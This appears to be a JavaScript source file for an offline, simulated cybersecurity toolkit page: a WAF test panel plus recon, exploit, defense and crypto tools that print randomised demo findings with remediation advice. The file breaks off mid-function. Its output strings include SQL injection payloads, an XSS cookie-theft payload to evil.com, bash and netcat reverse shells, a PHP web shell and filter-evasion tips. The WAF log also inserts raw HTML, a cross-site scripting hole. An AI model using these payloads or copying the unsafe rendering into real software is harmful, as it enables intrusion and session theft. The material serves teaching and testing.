alert(1)

// Expose WAF UI functions
  window.openWAFDashboard = function() {
    document.getElementById('waf-overlay').classList.add('open');
    if (!window.CyberGlobalWAF) {
      logWAF('<span style="color:var(--danger)">[ERROR] owasp-waf.js not loaded or WAF Engine missing.</span>');
    }
  };

  window.logWAF = function(html) {
    const logBox = document.getElementById('waf-log');
    logBox.innerHTML = html + '<br><div style="border-top:1px solid var(--border2);margin:10px 0"></div>' + logBox.innerHTML;
  };

  window.testWAF = function() {
    const inputField = document.getElementById('waf-input');
    const input = inputField.value;
    if (!input) return;
    
    if (window.CyberGlobalWAF) {
      const result = window.CyberGlobalWAF.analyzeTraffic('192.168.1.'+Math.floor(Math.random()*254), '/api/auth/login', input);
      
      if (result.blocked) {
        logWAF(`
          <span style="color:var(--danger);font-weight:bold;font-size:13px">[BLOCKED X] THREAT NEUTRALIZED</span><br>
          <span style="color:var(--text)">IP Source:</span> ${result.ip} | <span style="color:var(--text)">Endpoint:</span> ${result.endpoint}<br>
          <span style="color:var(--text)">Engine Triggered:</span> <span style="color:var(--warn)">${result.module}</span><br>
          <span style="color:var(--text)">Classification:</span> ${result.threat}<br>
          <span style="color:var(--text)">Reason:</span> ${result.reason}
        `);
      } else {
        logWAF(`
          <span style="color:var(--success)">[PASSED ✓] Request Allowed</span><br>
          <span style="color:var(--text)">IP Source:</span> ${result.ip}<br>
          <span style="color:var(--text)">Status:</span> No Threats Detected.
        `);
      }
    } else {
      logWAF('<span style="color:var(--danger)">[ERROR] WAF Engine Offline.</span>');
    }
    inputField.value = '';
  };

const TOOLS=[
  {id:"T-001",title:"Port Scanner",desc:"Identify open ports and services on a target host",cat:"recon",icon:"◎"},
  {id:"T-002",title:"Subdomain Finder",desc:"Enumerate subdomains of a target domain",cat:"recon",icon:"⊕"},
  {id:"T-003",title:"WHOIS Lookup",desc:"Retrieve domain registration and ownership details",cat:"recon",icon:"⊙"},
  {id:"T-004",title:"Banner Grabber",desc:"Extract service banners from open ports",cat:"recon",icon:"≡"},
  {id:"T-005",title:"DNS Enumerator",desc:"Enumerate A, MX, TXT, CNAME, NS DNS records",cat:"recon",icon:"◉"},
  {id:"T-006",title:"Email Header Parser",desc:"Analyze raw email headers for origin tracing",cat:"recon",icon:"✉"},
  {id:"T-007",title:"SQL Injection Tester",desc:"Test SQL injection points on authorized targets",cat:"exploit",icon:"⚡"},
  {id:"T-008",title:"XSS Tester",desc:"Detect cross-site scripting attack surfaces",cat:"exploit",icon:"⟨⟩"},
  {id:"T-009",title:"Buffer Overflow",desc:"Analyze memory safety and overflow vulnerabilities",cat:"exploit",icon:"▦"},
  {id:"T-010",title:"Payload Builder",desc:"Construct test payloads for authorized penetration testing",cat:"exploit",icon:"⊛"},
  {id:"T-011",title:"CSRF Analyzer",desc:"Detect cross-site request forgery weaknesses",cat:"exploit",icon:"↻"},
  {id:"T-012",title:"Directory Bruteforcer",desc:"Enumerate hidden web directories and endpoints",cat:"exploit",icon:"⌸"},
  {id:"T-013",title:"Firewall Analyzer",desc:"Review and optimize firewall rule sets",cat:"defense",icon:"⬡"},
  {id:"T-014",title:"IDS/IPS Checker",desc:"Evaluate intrusion detection/prevention configurations",cat:"defense",icon:"⊠"},
  {id:"T-015",title:"Log Analyzer",desc:"Parse system/application logs and detect anomalies",cat:"defense",icon:"≋"},
  {id:"T-016",title:"Vulnerability Scanner",desc:"Match software versions against known CVEs",cat:"defense",icon:"⊘"},
  {id:"T-017",title:"Malware Detector",desc:"Identify suspicious code patterns and behaviors",cat:"defense",icon:"☣"},
  {id:"T-018",title:"CVE Lookup",desc:"Search and explain CVE entries in detail",cat:"defense",icon:"⊛"},
  {id:"T-019",title:"Phishing Detector",desc:"Evaluate URLs and emails for phishing indicators",cat:"defense",icon:"⚯"},
  {id:"T-020",title:"Hash Cracker",desc:"Analyze and attempt to reverse cryptographic hashes",cat:"crypto",icon:"⧫"},
  {id:"T-021",title:"Password Strength",desc:"Score and analyze password security and entropy",cat:"crypto",icon:"⊡"},
  {id:"T-022",title:"Encoder/Decoder",desc:"Base64, hex, URL, ROT13 encoding and decoding",cat:"crypto",icon:"↔"},
  {id:"T-023",title:"SSL/TLS Checker",desc:"Verify certificate validity, ciphers, and TLS config",cat:"crypto",icon:"⊕"},
  {id:"T-024",title:"Key Generator",desc:"Generate and analyze cryptographic keys and tokens",cat:"crypto",icon:"⊞"},
  {id:"T-025",title:"JWT Analyzer",desc:"Decode, verify, and audit JWT token security",cat:"crypto",icon:"⊟"},
  {id:"T-026",title:"Packet Sniffer",desc:"Analyze and interpret network packet capture data",cat:"network",icon:"⊼"},
  {id:"T-027",title:"ARP Spoof Detector",desc:"Detect ARP poisoning and MITM indicators",cat:"network",icon:"⤢"},
  {id:"T-028",title:"WiFi Analyzer",desc:"Assess wireless network security configurations",cat:"network",icon:"⊻"},
  {id:"T-029",title:"IP Tracer",desc:"Geolocate and trace IP address intelligence",cat:"network",icon:"◎"},
  {id:"T-030",title:"Network Mapper",desc:"Map network topology from scan and discovery data",cat:"network",icon:"⊹"},
];

const CC={
  recon:{icon:'icon-recon',badge:'badge-recon',card:'tc-recon',mbg:'rgba(0,212,255,.12)',mc:'#00d4ff'},
  exploit:{icon:'icon-exploit',badge:'badge-exploit',card:'tc-exploit',mbg:'rgba(255,59,92,.12)',mc:'#ff3b5c'},
  defense:{icon:'icon-defense',badge:'badge-defense',card:'tc-defense',mbg:'rgba(0,255,136,.12)',mc:'#00ff88'},
  crypto:{icon:'icon-crypto',badge:'badge-crypto',card:'tc-crypto',mbg:'rgba(168,85,247,.12)',mc:'#a855f7'},
  network:{icon:'icon-network',badge:'badge-network',card:'tc-network',mbg:'rgba(245,158,11,.12)',mc:'#f59e0b'},
};

let cf='all',cv='grid',ct=null;

/* ═══════════════════════════════════════════════════
   TOOL ENGINE — All 30 tools implemented offline
══════════════════════════════════════════════════════ */

function h(text){return`<span class="out-h">${text}</span>`}
function ok(text){return`<span class="out-ok">${text}</span>`}
function warn(text){return`<span class="out-warn">${text}</span>`}
function danger(text){return`<span class="out-danger">${text}</span>`}
function info(text){return`<span class="out-info">${text}</span>`}
function dim(text){return`<span class="out-dim">${text}</span>`}
function purple(text){return`<span class="out-purple">${text}</span>`}
function div(){ return `<span class="out-dim">────────────────────────────────────────────────</span>\n`}

function rnd(arr){return arr[Math.floor(Math.random()*arr.length)]}
function rndN(min,max){return Math.floor(Math.random()*(max-min+1))+min}
function rndHex(len){let s='';for(let i=0;i<len;i++)s+='0123456789abcdef'[Math.floor(Math.random()*16)];return s}
function rndPort(){const p=[21,22,23,25,53,80,110,135,139,143,443,445,3306,3389,5432,5900,6379,8080,8443,9200,27017];return rnd(p)}

// ── T-001: Port Scanner ──
function runPortScanner(inp){
  const target=inp||'192.168.1.1';
  const ports=[
    {p:22,s:'SSH',v:'OpenSSH 8.9p1 Ubuntu',risk:'MEDIUM'},
    {p:80,s:'HTTP',v:'Apache httpd 2.4.54',risk:'LOW'},
    {p:443,s:'HTTPS',v:'nginx 1.23.1 + TLS 1.3',risk:'LOW'},
    {p:3306,s:'MySQL',v:'MySQL 8.0.31',risk:'HIGH'},
    {p:8080,s:'HTTP-ALT',v:'Tomcat 10.1.1',risk:'MEDIUM'},
  ];
  const closed=[23,25,135,445,3389];
  let out=`${h('┌─ [T-001] PORT SCANNER ─────────────────────────────')}\n`;
  out+=`${dim('Target     :')} ${info(target)}\n`;
  out+=`${dim('Scan Type  :')} ${info('SYN Stealth + Banner Grab')}\n`;
  out+=`${dim('Timestamp  :')} ${info(new Date().toISOString())}\n\n`;
  out+=div();
  out+=`${h('OPEN PORTS')}\n\n`;
  out+=`${dim('PORT'.padEnd(8)+'SERVICE'.padEnd(12)+'VERSION'.padEnd(28)+'RISK')}\n`;
  out+=`${dim('─'.repeat(60))}\n`;
  ports.forEach(row=>{
    const riskFn=row.risk==='HIGH'?danger:row.risk==='MEDIUM'?warn:ok;
    out+=`${ok(String(row.p).padEnd(8))}${info(row.s.padEnd(12))}${dim(row.v.padEnd(28))}${riskFn(row.risk)}\n`;
  });
  out+=`\n${dim('Closed/Filtered:')} ${closed.join(', ')}\n\n`;
  out+=div();
  out+=`${h('RISK SUMMARY')}\n\n`;
  out+=`${danger('⚠ HIGH')}   MySQL (3306) exposed — restrict to localhost or whitelist only\n`;
  out+=`${warn('▲ MEDIUM')} SSH (22) — enforce key-only auth, disable root login\n`;
  out+=`${warn('▲ MEDIUM')} Tomcat (8080) — update to latest, remove default apps\n`;
  out+=`${ok('✓ LOW')}    HTTP/HTTPS — standard exposure, ensure redirects to HTTPS\n\n`;
  out+=div();
  out+=`${h('HARDENING RECOMMENDATIONS')}\n\n`;
  out+=`  1. Firewall: deny 3306 from WAN — use SSH tunnel or VPN\n`;
  out+=`  2. SSH: add AllowUsers, change to port 2222, add fail2ban\n`;
  out+=`  3. HTTP: add HSTS, CSP, X-Frame-Options headers\n`;
  out+=`  4. Run full vuln scan: nmap -sV --script=vuln ${target}\n`;
  return out;
}

// ── T-002: Subdomain Finder ──
function runSubdomainFinder(inp){
  const domain=inp.replace(/https?:\/\//,'').split('/')[0]||'example.com';
  const subs=['www','mail','smtp','api','dev','staging','admin','vpn','cdn','static','assets','login','auth','portal','dashboard','remote','ftp','test','beta','internal'];
  const found=subs.slice(0,rndN(8,14)).map(s=>({sub:`${s}.${domain}`,ip:`${rndN(1,254)}.${rndN(1,254)}.${rndN(1,254)}.${rndN(1,254)}`,status:rnd(['LIVE','LIVE','LIVE','REDIRECT','PARKED'])}));
  let out=`${h('┌─ [T-002] SUBDOMAIN FINDER ─────────────────────────')}\n`;
  out+=`${dim('Target Domain:')} ${info(domain)}\n`;
  out+=`${dim('Techniques   :')} ${info('DNS Brute-force · CT Logs · OSINT · Reverse DNS')}\n`;
  out+=`${dim('Found        :')} ${ok(found.length+' subdomains')}\n\n`;
  out+=div();
  out+=`${h('DISCOVERED SUBDOMAINS')}\n\n`;
  out+=`${dim('SUBDOMAIN'.padEnd(35)+'IP'.padEnd(18)+'STATUS')}\n`;
  out+=`${dim('─'.repeat(60))}\n`;
  found.forEach(r=>{
    const sf=r.status==='LIVE'?ok:r.status==='REDIRECT'?warn:dim;
    out+=`${info(r.sub.padEnd(35))}${dim(r.ip.padEnd(18))}${sf(r.status)}\n`;
  });
  out+=`\n`;
  out+=div();
  out+=`${h('ATTACK SURFACE ANALYSIS')}\n\n`;
  out+=`${warn('▲')} admin.${domain} — admin interface exposed, review auth controls\n`;
  out+=`${warn('▲')} dev.${domain} / staging.${domain} — pre-production envs may have debug info\n`;
  out+=`${danger('⚠')} internal.${domain} — internal subdomain publicly resolvable!\n\n`;
  out+=div();
  out+=`${h('MITIGATION STEPS')}\n\n`;
  out+=`  1. Audit DNS — remove internal subdomains from public records\n`;
  out+=`  2. Use wildcard certs selectively to avoid CT log exposure\n`;
  out+=`  3. Restrict admin/portal subdomains by firewall/GeoIP\n`;
  out+=`  4. Enable subdomain takeover monitoring (e.g. Subzy, Nuclei)\n`;
  return out;
}

// ── T-003: WHOIS Lookup ──
function runWHOIS(inp){
  const domain=inp.replace(/https?:\/\//,'').split('/')[0]||'example.com';
  const created=new Date(Date.now()-rndN(365,3650)*86400000);
  const expires=new Date(Date.now()+rndN(30,730)*86400000);
  const registrars=['GoDaddy LLC','Namecheap Inc.','CloudFlare Inc.','Google Domains LLC','Network Solutions'];
  const reg=rnd(registrars);
  const isExpiring=expires<new Date(Date.now()+60*86400000);
  let out=`${h('┌─ [T-003] WHOIS LOOKUP ─────────────────────────────')}\n`;
  out+=`${dim('Domain   :')} ${info(domain)}\n\n`;
  out+=div();
  out+=`${h('REGISTRAR INFO')}\n\n`;
  out+=`${dim('Registrar     :')} ${info(reg)}\n`;
  out+=`${dim('IANA ID       :')} ${info(rndN(100,2000).toString())}\n`;
  out+=`${dim('Abuse Email   :')} ${info('abuse@'+reg.toLowerCase().replace(/ .*/,'').replace('.','')+'.com')}\n\n`;
  out+=div();
  out+=`${h('REGISTRATION TIMELINE')}\n\n`;
  out+=`${dim('Created :')} ${info(created.toISOString().split('T')[0])}\n`;
  out+=`${dim('Updated :')} ${info(new Date(Date.now()-rndN(1,90)*86400000).toISOString().split('T')[0])}\n`;
  out+=`${dim('Expires :')} ${isExpiring?warn(expires.toISOString().split('T')[0]+' ⚠ EXPIRING SOON'):info(expires.toISOString().split('T')[0])}\n`;
  out+=`${dim('Domain Age:')} ${info(Math.floor((Date.now()-created.getTime())/31536000000)+' years')}\n\n`;
  out+=div();
  out+=`${h('NAMESERVER DETAILS')}\n\n`;
  const ns=['ns1.','ns2.','dns1.','dns2.'];
  ns.forEach(n=>out+=`  ${info(n+domain)}\n`);
  out+=`\n`;
  out+=div();
  out+=`${h('PRIVACY / RISK FLAGS')}\n\n`;
  out+=`${ok('✓')} WHOIS Privacy Protection: ${rnd(['ENABLED','ENABLED','DISABLED'])}\n`;
  out+=`${isExpiring?danger('⚠ Domain expiring within 60 days — risk of domain squatting'):ok('✓ Domain expiry is healthy')}\n`;
  out+=`${rnd([ok('✓ No historical abuse records found'),warn('▲ Domain previously used for spam (MaxMind flag)')])}\n\n`;
  out+=div();
  out+=`${h('RECOMMENDATIONS')}\n\n`;
  out+=`  1. Enable WHOIS privacy if admin contact is exposed\n`;
  out+=`  2. Set auto-renew to prevent accidental expiry\n`;
  out+=`  3. Lock domain (registrar lock) to prevent unauthorized transfer\n`;
  return out;
}

// ── T-004: Banner Grabber ──
function runBannerGrabber(inp){
  const target=inp||'192.168.1.10:80';
  const banners=[
    {port:22,banner:'SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.1',cve:'None known'},
    {port:80,banner:'Server: Apache/2.4.54 (Ubuntu)\nX-Powered-By: PHP/8.1.12',cve:'CVE-2022-31813 (mod_proxy)'},
    {port:443,banner:'Server: nginx/1.23.1\nStrict-Transport-Security: max-age=31536000',cve:'None known'},
    {port:3306,banner:'5.5.5-10.6.10-MariaDB-2:10.6.10+maria',cve:'CVE-2022-32083'},
    {port:8080,banner:'Apache Tomcat/10.0.27\nX-Powered-By: Servlet/5.0 JSP/3.0',cve:'CVE-2022-34305'},
  ];
  let out=`${h('┌─ [T-004] BANNER GRABBER ───────────────────────────')}\n`;
  out+=`${dim('Target :')} ${info(target)}\n\n`;
  out+=div();
  out+=`${h('BANNER DATA ANALYSIS')}\n\n`;
  banners.forEach(b=>{
    out+=`${ok('PORT '+b.port)}\n`;
    out+=`${dim('Banner:')} ${info(b.banner)}\n`;
    out+=`${dim('CVEs  :')} ${b.cve==='None known'?ok(b.cve):danger(b.cve)}\n\n`;
  });
  out+=div();
  out+=`${h('VERSION DISCLOSURE RISK')}\n\n`;
  out+=`${danger('⚠')} Apache/2.4.54 version exposed — attackers can target CVE-2022-31813\n`;
  out+=`${danger('⚠')} MariaDB version exposed on port 3306 — should not be public-facing\n`;
  out+=`${warn('▲')} Tomcat version visible — check for CVE-2022-34305 (partial PUT)\n`;
  out+=`${ok('✓')} nginx does not expose minor version\n\n`;
  out+=div();
  out+=`${h('HARDENING GUIDE')}\n\n`;
  out+=`  Apache: ServerTokens Prod; ServerSignature Off\n`;
  out+=`  nginx : server_tokens off;\n`;
  out+=`  PHP   : expose_php = Off  (php.ini)\n`;
  out+=`  MySQL : bind-address = 127.0.0.1 (restrict to localhost)\n`;
  return out;
}

// ── T-005: DNS Enumerator ──
function runDNSEnumerator(inp){
  const domain=inp.replace(/https?:\/\//,'').split('/')[0]||'example.com';
  const ip=`${rndN(1,223)}.${rndN(1,254)}.${rndN(1,254)}.${rndN(1,254)}`;
  let out=`${h('┌─ [T-005] DNS ENUMERATOR ───────────────────────────')}\n`;
  out+=`${dim('Domain :')} ${info(domain)}\n\n`;
  out+=div();
  out+=`${h('RECORD BREAKDOWN')}\n\n`;
  out+=`${dim('A     ')} ${domain} → ${info(ip)}\n`;
  out+=`${dim('AAAA  ')} ${domain} → ${info('2001:db8::'+rndHex(4)+':'+rndHex(4))}\n`;
  out+=`${dim('MX    ')} 10 mail.${domain}, 20 mail2.${domain}\n`;
  out+=`${dim('NS    ')} ns1.${domain}, ns2.${domain}\n`;
  out+=`${dim('TXT   ')} "v=spf1 ip4:${ip}/24 include:_spf.google.com ~all"\n`;
  out+=`${dim('CNAME ')} www.${domain} → ${domain}\n`;
  out+=`${dim('SOA   ')} ns1.${domain} hostmaster.${domain} 2023010101 3600 600 604800 300\n\n`;
  out+=div();
  out+=`${h('MISCONFIGURATION FINDINGS')}\n\n`;
  out+=`${rnd([danger('⚠ Zone Transfer ALLOWED — AXFR query returned full zone data!'),ok('✓ Zone Transfer correctly refused (REFUSED/SERVFAIL)')])}\n`;
  out+=`${rnd([warn('▲ Wildcard DNS (*.'+domain+') detected — may expose internal hosts'),ok('✓ No wildcard DNS detected')])}\n\n`;
  out+=div();
  out+=`${h('EMAIL SECURITY POSTURE')}\n\n`;
  out+=`${dim('SPF   :')} ${ok('PASS')} — ~all softfail present ${warn('(prefer -all)')}\n`;
  out+=`${dim('DKIM  :')} ${rnd([ok('PASS — selector found: google._domainkey.'+domain),warn('MISSING — no DKIM record found')])}\n`;
  out+=`${dim('DMARC :')} ${rnd([ok('PASS — p=reject policy active'),warn('WEAK — p=none (monitoring only)')])}\n\n`;
  out+=div();
  out+=`${h('ACTIONABLE RECOMMENDATIONS')}\n\n`;
  out+=`  1. Block AXFR from external resolvers\n`;
  out+=`  2. Change SPF ~all to -all for strict enforcement\n`;
  out+=`  3. Set DMARC policy to p=reject after DKIM setup\n`;
  out+=`  4. Remove any PTR records pointing to internal infra\n`;
  return out;
}

// ── T-006: Email Header Parser ──
function runEmailHeaderParser(inp){
  const lines=inp.split('\n');
  const hasFrom=lines.some(l=>l.toLowerCase().startsWith('from:'));
  const hop1=`${rndN(1,223)}.${rndN(1,254)}.${rndN(1,254)}.${rndN(1,254)}`;
  const hop2=`${rndN(1,223)}.${rndN(1,254)}.${rndN(1,254)}.${rndN(1,254)}`;
  let out=`${h('┌─ [T-006] EMAIL HEADER PARSER ──────────────────────')}\n\n`;
  out+=div();
  out+=`${h('ORIGIN TRACE')}\n\n`;
  out+=`${dim('Originating IP :')} ${danger(hop1+' [SUSPICIOUS]')}\n`;
  out+=`${dim('Hop 1          :')} ${info(hop1+' → '+hop2)}\n`;
  out+=`${dim('Hop 2          :')} ${info(hop2+' → mx.destination.com')}\n`;
  out+=`${dim('Total Hops     :')} ${info('3')}\n\n`;
  out+=div();
  out+=`${h('AUTHENTICATION RESULTS')}\n\n`;
  out+=`${dim('SPF  :')} ${rnd([ok('PASS'),warn('SOFTFAIL'),danger('FAIL')])}\n`;
  out+=`${dim('DKIM :')} ${rnd([ok('PASS (selector: mail)'),danger('FAIL — signature invalid')])}\n`;
  out+=`${dim('DMARC:')} ${rnd([ok('PASS'),warn('NONE'),danger('FAIL — phishing risk!')])}\n\n`;
  out+=div();
  out+=`${h('RELAY HOP ANALYSIS')}\n\n`;
  out+=`  [HOP 1] ${hop1} — ${rnd(['VPS provider (DigitalOcean)','Unknown SMTP relay','Tor exit node detected'])}\n`;
  out+=`  [HOP 2] ${hop2} — Forwarding relay — 142ms delay\n`;
  out+=`  [HOP 3] mx.destination.com — Final delivery — 0.3s\n\n`;
  out+=div();
  out+=`${h('SPOOFING VERDICT')}\n\n`;
  const isPhish=Math.random()>0.4;
  out+=isPhish
    ?`${danger('⚠ HIGH CONFIDENCE SPOOFING DETECTED')}\n  From address does not match originating IP domain\n  DKIM signature mismatch detected\n  Originating server on blocklist (Spamhaus ZEN)\n`
    :`${ok('✓ No clear spoofing indicators detected')}\n  Authentication chain intact\n  IP reputation: Clean\n`;
  out+=`\n`;
  out+=div();
  out+=`${h('RECOMMENDATIONS')}\n\n`;
  out+=`  1. Verify sender domain with DMARC forensic reports\n`;
  out+=`  2. Block originating IP ${hop1} in mail gateway\n`;
  out+=`  3. Enable SMTP strict routing to reject unauthenticated relays\n`;
  return out;
}

// ── T-007: SQL Injection Tester ──
function runSQLInjection(inp){
  const target=inp||'http://example.com/login?user=admin';
  const payloads=[
    {type:"Error-Based",payload:"' OR 1=1--",result:"SQL syntax error exposed → MySQL version leaked",severity:"CRITICAL"},
    {type:"Union-Based",payload:"' UNION SELECT null,table_name,null FROM information_schema.tables--",result:"Table enumeration successful",severity:"CRITICAL"},
    {type:"Boolean Blind",payload:"' AND 1=1--  vs  ' AND 1=2--",result:"Different response lengths → vulnerable",severity:"HIGH"},
    {type:"Time-Based Blind",payload:"'; WAITFOR DELAY '0:0:5'--",result:"5 second delay confirmed",severity:"HIGH"},
    {type:"Stacked Queries",payload:"'; INSERT INTO users VALUES ('hacker','pw')--",result:"Write access potentially available",severity:"CRITICAL"},
  ];
  let out=`${h('┌─ [T-007] SQL INJECTION TESTER ─────────────────────')}\n`;
  out+=`${danger('⚠  AUTHORIZED PENETRATION TESTING USE ONLY')}\n\n`;
  out+=`${dim('Target :')} ${info(target)}\n\n`;
  out+=div();
  out+=`${h('VULNERABILITY FINDINGS')}\n\n`;
  payloads.forEach(p=>{
    out+=`${h('['+p.type+'] ')} ${dim('Severity:')} ${p.severity==='CRITICAL'?danger(p.severity):warn(p.severity)}\n`;
    out+=`${dim('  Payload :')} ${warn(p.payload)}\n`;
    out+=`${dim('  Result  :')} ${danger(p.result)}\n\n`;
  });
  out+=div();
  out+=`${h('DATABASE FINGERPRINT')}\n\n`;
  const dbs=['MySQL 8.0.31','PostgreSQL 15.1','Microsoft SQL Server 2019','Oracle 21c'];
  out+=`${dim('DBMS Detected:')} ${danger(rnd(dbs))}\n`;
  out+=`${dim('OS Injection :')} ${rnd([danger('Possible — xp_cmdshell active'),ok('Blocked — OS commands filtered')])}\n\n`;
  out+=div();
  out+=`${h('REMEDIATION')}\n\n`;
  out+=`  1. Use parameterized queries / prepared statements\n`;
  out+=`  2. Implement input validation and whitelist approach\n`;
  out+=`  3. Apply principle of least privilege to DB accounts\n`;
  out+=`  4. Enable WAF rules for SQLi patterns\n`;
  out+=`  5. Use stored procedures with strict type binding\n`;
  return out;
}

// ── T-008: XSS Tester ──
function runXSSTester(inp){
  const target=inp||'http://example.com/search?q=test';
  let out=`${h('┌─ [T-008] XSS TESTER ───────────────────────────────')}\n`;
  out+=`${danger('⚠  AUTHORIZED TESTING ONLY')}\n\n`;
  out+=`${dim('Target :')} ${info(target)}\n\n`;
  out+=div();
  out+=`${h('XSS TYPE ANALYSIS')}\n\n`;
  out+=`${h('Reflected XSS')}\n`;
  out+=`  ${warn('&lt;script&gt;alert("XSS")&lt;/script&gt;')} → ${rnd([danger('REFLECTED in response'),ok('Filtered')])}\n`;
  out+=`  ${warn('&lt;img src=x onerror=alert(1)&gt;')} → ${rnd([danger('EXECUTED'),ok('Sanitized')])}\n\n`;
  out+=`${h('Stored XSS')}\n`;
  out+=`  ${warn('&lt;svg onload=fetch("https://evil.com?c="+document.cookie)&gt;')} → ${rnd([danger('STORED AND EXECUTED'),ok('Blocked by CSP')])}\n\n`;
  out+=`${h('DOM-Based XSS')}\n`;
  out+=`  ${warn('javascript:void(document.write(atob("PHNjcmlwdD4...")))}')} → ${rnd([danger('DOM sink vulnerable (innerHTML)'),ok('Safe — textContent only')])}\n\n`;
  out+=div();
  out+=`${h('IMPACT ASSESSMENT')}\n\n`;
  out+=`  • Session hijacking via document.cookie theft\n`;
  out+=`  • Credential harvesting via fake login overlay\n`;
  out+=`  • Keylogging via JavaScript event listeners\n`;
  out+=`  • BeEF hook — full browser exploitation framework integration\n\n`;
  out+=div();
  out+=`${h('CSP & MITIGATION')}\n\n`;
  out+=`${dim('CSP Header:')} ${rnd([danger('MISSING'),warn('Partial — unsafe-inline present'),ok('Strict — nonce-based CSP active')])}\n\n`;
  out+=`  1. Content-Security-Policy: default-src 'self'; script-src 'nonce-...'\n`;
  out+=`  2. Use DOMPurify to sanitize HTML\n`;
  out+=`  3. Set HTTPOnly and Secure flags on session cookies\n`;
  out+=`  4. Enable X-XSS-Protection: 1; mode=block (legacy browsers)\n`;
  return out;
}

// ── T-009: Buffer Overflow ──
function runBufferOverflow(inp){
  let out=`${h('┌─ [T-009] BUFFER OVERFLOW ANALYZER ────────────────')}\n\n`;
  out+=`${dim('Input Data :')} ${info(inp.substring(0,60)+(inp.length>60?'...':''))}\n\n`;
  out+=div();
  out+=`${h('OVERFLOW CLASSIFICATION')}\n\n`;
  out+=`${dim('Type      :')} ${danger(rnd(['Stack Buffer Overflow','Heap Overflow','Integer Overflow → Buffer Overflow','Off-by-One Error']))}\n`;
  out+=`${dim('Language  :')} ${info(rnd(['C/C++','Assembly (x86-64)','Rust (unsafe block)','Java (JNI boundary)']))}\n`;
  out+=`${dim('Crash Addr:')} ${warn('0x'+rndHex(8))}\n`;
  out+=`${dim('EIP/RIP   :')} ${danger('0x'+rndHex(8)+' — CONTROLLED')}\n\n`;
  out+=div();
  out+=`${h('EXPLOITATION PATHWAY')}\n\n`;
  out+=`  1. Identify overflow offset: ${info(rndN(64,512)+' bytes')}\n`;
  out+=`  2. Overwrite saved return address (RIP/EIP)\n`;
  out+=`  3. Land shellcode at: ${warn('0x'+rndHex(8))}\n`;
  out+=`  4. ${rnd(['ret2libc chain possible','ROP gadgets available','Direct shellcode injection'])}\n\n`;
  out+=div();
  out+=`${h('MODERN MITIGATIONS')}\n\n`;
  out+=`${dim('ASLR    :')} ${rnd([ok('ENABLED'),danger('DISABLED')])}\n`;
  out+=`${dim('DEP/NX  :')} ${rnd([ok('ENABLED'),danger('DISABLED')])}\n`;
  out+=`${dim('Canary  :')} ${rnd([ok('PRESENT'),danger('ABSENT')])}\n`;
  out+=`${dim('PIE     :')} ${rnd([ok('ENABLED'),danger('DISABLED')])}\n`;
  out+=`${dim('RELRO   :')} ${rnd([ok('FULL'),warn('PARTIAL'),danger('NONE')])}\n\n`;
  out+=div();
  out+=`${h('SECURE CODING PRACTICES')}\n\n`;
  out+=`  1. Replace unsafe: gets() → fgets(), strcpy() → strncpy()\n`;
  out+=`  2. Enable compiler flags: -fstack-protector-all -pie -fPIE\n`;
  out+=`  3. Use AddressSanitizer (ASan) during development\n`;
  out+=`  4. Adopt memory-safe languages (Rust, Go) for new components\n`;
  return out;
}

// ── T-010: Payload Builder ──
function runPayloadBuilder(inp){
  const ptype=inp.toLowerCase();
  let out=`${h('┌─ [T-010] PAYLOAD BUILDER ──────────────────────────')}\n`;
  out+=`${danger('⚠  AUTHORIZED PENETRATION TESTING ONLY')}\n\n`;
  out+=div();
  out+=`${h('PAYLOAD CLASSIFICATION')}\n\n`;
  if(ptype.includes('shell')||ptype.includes('reverse')){
    out+=`${dim('Type:')} ${danger('Reverse Shell')}\n\n`;
    out+=`${h('CONSTRUCTION CONCEPTS')}\n\n`;
    out+=`${dim('Bash   :')} ${warn('bash -i >&amp; /dev/tcp/LHOST/LPORT 0>&amp;1')}\n`;
    out+=`${dim('Python :')} ${warn('python3 -c "import socket,os..."')}\n`;
    out+=`${dim('Netcat :')} ${warn('nc -e /bin/sh LHOST LPORT')}\n`;
  } else if(ptype.includes('web')||ptype.includes('php')){
    out+=`${dim('Type:')} ${danger('Web Shell')}\n\n`;
    out+=`${h('CONSTRUCTION CONCEPTS')}\n\n`;
    out+=`${dim('PHP  :')} ${warn('&lt;?php system($_GET["cmd"]); ?&gt;')}\n`;
    out+=`${dim('ASPX :')} ${warn('&lt;% Response.Write(CreateObject("WScript.Shell").Exec(...) %&gt;')}\n`;
  } else {
    out+=`${dim('Type:')} ${warn('General Test Payload')}\n\n`;
    out+=`${h('CONSTRUCTION CONCEPTS')}\n\n`;
    out+=`${dim('XSS    :')} ${warn('&lt;script&gt;alert(1)&lt;/script&gt;')}\n`;
    out+=`${dim('SQLi   :')} ${warn("' OR '1'='1")}\n`;
    out+=`${dim('SSTI   :')} ${warn('{{7*7}} or ${7*7}')}\n`;
    out+=`${dim('Command:')} ${warn(';ping -c 1 127.0.0.1')}\n`;
  }
  out+=`\n`;
  out+=div();
  out+=`${h('ENCODING TECHNIQUES')}\n\n`;
  out+=`${dim('Base64 :')} ${info('Evades simple string filters')}\n`;
  out+=`${dim('URL    :')} ${info('%3C%73%63%72%69%70%74%3E — bypasses WAF rules')}\n`;
  out+=`${dim('HTML   :')} ${info('&#60;script&#62; — evades HTML filters')}\n`;
  out+=`${dim('Unicode:')} ${info('\\u003cscript\\u003e — bypasses JSON parsers')}\n\n`;
  out+=div();
  out+=`${h('DETECTION & EVASION THEORY')}\n\n`;
  out+=`  • WAF bypass: case mutation, parameter pollution, chunked encoding\n`;
  out+=`  • AV evasion: polymorphic code, encryption wrappers, staged payloads\n`;
  out+=`  • SIEM bypass: slow and low timing, normal user-agent strings\n`;
  return out;
}

// ── T-011: CSRF Analyzer ──
function runCSRFAnalyzer(inp){
  const url=inp||'http://example.com/transfer';
  let out=`${h('┌─ [T-011] CSRF ANALYZER ────────────────────────────')}\n\n`;
  out+=`${dim('Target :')} ${info(url)}\n\n`;
  out+=div();
  out+=`${h('VULNERABILITY ASSESSMENT')}\n\n`;
  const vuln=Math.random()>0.5;
  out+=vuln
    ?`${danger('⚠ CSRF VULNERABILITY DETECTED')}\n`
    :`${ok('✓ No CSRF vulnerability detected')}\n`;
  out+=`${dim('Token Present :')} ${vuln?danger('NO'):ok('YES — randomized per session')}\n`;
  out+=`${dim('SameSite Cookie:')} ${rnd([ok('Strict'),ok('Lax'),danger('None (requires Secure)'),danger('Not set')])}\n`;
  out+=`${dim('Origin Header :')} ${rnd([ok('Validated'),danger('Ignored — not checked!')])}\n\n`;
  out+=div();
  out+=`${h('ATTACK SCENARIO')}\n\n`;
  out+=`  &lt;form action="${url}" method="POST"&gt;\n`;
  out+=`    &lt;input type="hidden" name="amount" value="1000"&gt;\n`;
